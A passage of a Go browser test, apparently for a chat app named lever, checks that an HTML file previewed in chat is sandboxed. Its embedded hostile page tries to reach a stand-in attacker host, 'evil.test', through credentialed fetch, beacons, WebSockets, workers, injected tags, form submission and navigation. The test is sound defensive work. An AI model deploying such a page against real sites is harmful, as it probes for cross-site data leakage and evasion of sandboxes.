    await attempt(name + ' fetch', async () => (await fetch(base + '/fetch', { credentials: 'include' })).status);
    await attempt(name + ' fetch no-cors', async () => (await fetch(base + '/nocors', { mode: 'no-cors', credentials: 'include' })).type);
    await attempt(name + ' beacon', () => { navigator.sendBeacon(base + '/beacon', 'x'); return 'sent'; });
    await attempt(name + ' socket', () => { new WebSocket(base.replace('https', 'wss') + '/ws'); return 'made'; });
    await attempt(name + ' worker', () => { new Worker(base + '/worker'); return 'made'; });
    document.body.insertAdjacentHTML('beforeend', '<img src="' + base + '/img"><link rel=stylesheet href="' + base + '/css"><iframe src="' + base + '/frame"></iframe>'
      + '<object data="' + base + '/object"></object><video src="' + base + '/video"></video><form method=post action="' + base + '/form"><input name=a></form>');
    await attempt(name + ' form', () => { [...document.forms].at(-1).submit(); return 'sent'; });
    const s = document.createElement('script');
    s.src = base + '/script';
    document.body.append(s);
  }
  await wait(500);
  parent.postMessage(got, '*');
  await wait(200);
  location.href = 'LEVER/lever/api/agents?from=frame/nav';
  await wait(300);
  location.href = 'EVIL/nav';
})();
</script>`

// TestFilePageIsLockedInChromium opens a hostile page as a person would, in
// lever's own page of the file, on lever's real routes and policies: no
// request of it reaches lever or another site, and it reads nothing.
func TestFilePageIsLockedInChromium(t *testing.T) {
	node, chrome, nodePath := playwright(t)
	leverLn, evilLn := listenLocal(t), listenLocal(t)
	lever := leverLn.Addr().String()
	_, evilPort, _ := net.SplitHostPort(evilLn.Addr().String())
	evil := "https://evil.test:" + evilPort

	var mu sync.Mutex
	var atEvil, atLever []string
	seen := func(list *[]string, r *http.Request) {
		mu.Lock()
		defer mu.Unlock()
		*list = append(*list, r.Method+" "+r.URL.String()+" "+r.Header.Get("Sec-Fetch-Dest"))
	}
	serveTLSAs(t, evilLn, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path != "/favicon.ico" { // the browser's own, for the page of the control
			seen(&atEvil, r)
		}
		w.Header().Set("Access-Control-Allow-Origin", "*")
	}))
	cfg, fc := filesConfig(t)
	cfg.ServeHost = lever
	fc.ff.data = strings.NewReplacer("EVIL", evil, "LEVER", "https://"+lever).Replace(hostilePage)
	file := ChatFile{Name: "report.html", Size: int64(len(fc.ff.data)), Kind: chatfiles.KindPage, Preview: true}
	fc.ff.files = []ChatFile{file}
	fc.pages[chatOp+" "+roomOpW1] = ChatPage{Messages: []ChatMessage{{ID: testMessage, Seq: 1, Kind: "msg", FromKind: "agent", From: "w1",
		Time: time.Now().UTC(), Files: []ChatFile{file}}}}
	h := newTestHandler(cfg)
	serveTLSAs(t, leverLn, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if strings.Contains(r.URL.String(), "from=frame") {
			seen(&atLever, r)
		}
		h.ServeHTTP(w, r)
	}))

	ctx, cancel := context.WithTimeout(context.Background(), 90*time.Second)
	defer cancel()
	path := roomOpW1 + "/" + testMessage + "/0"
	cmd := exec.CommandContext(ctx, node, "fileframe.browser.mjs", "https://"+lever, chrome, "/lever/file/"+path+"#1", "/lever/view/"+path, evil)
	cmd.Dir = "chatui"
	cmd.Env = append(os.Environ(), "NODE_PATH="+nodePath, "NODE_NO_WARNINGS=1")
	cmd.WaitDelay = 5 * time.Second
	out, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("fileframe.browser.mjs: %v\n%s", err, out)
	}
	t.Logf("%s", out)
	mu.Lock()
	defer mu.Unlock()
	// The browser script asks the other site for one page itself, last: the
	// listener works.
	if len(atEvil) != 1 || !strings.HasPrefix(atEvil[0], "GET /control ") {
		t.Errorf("the other site was asked %q", atEvil)
	}
	if len(atLever) != 0 {
		t.Errorf("the frame asked lever %q", atLever)
	}
}
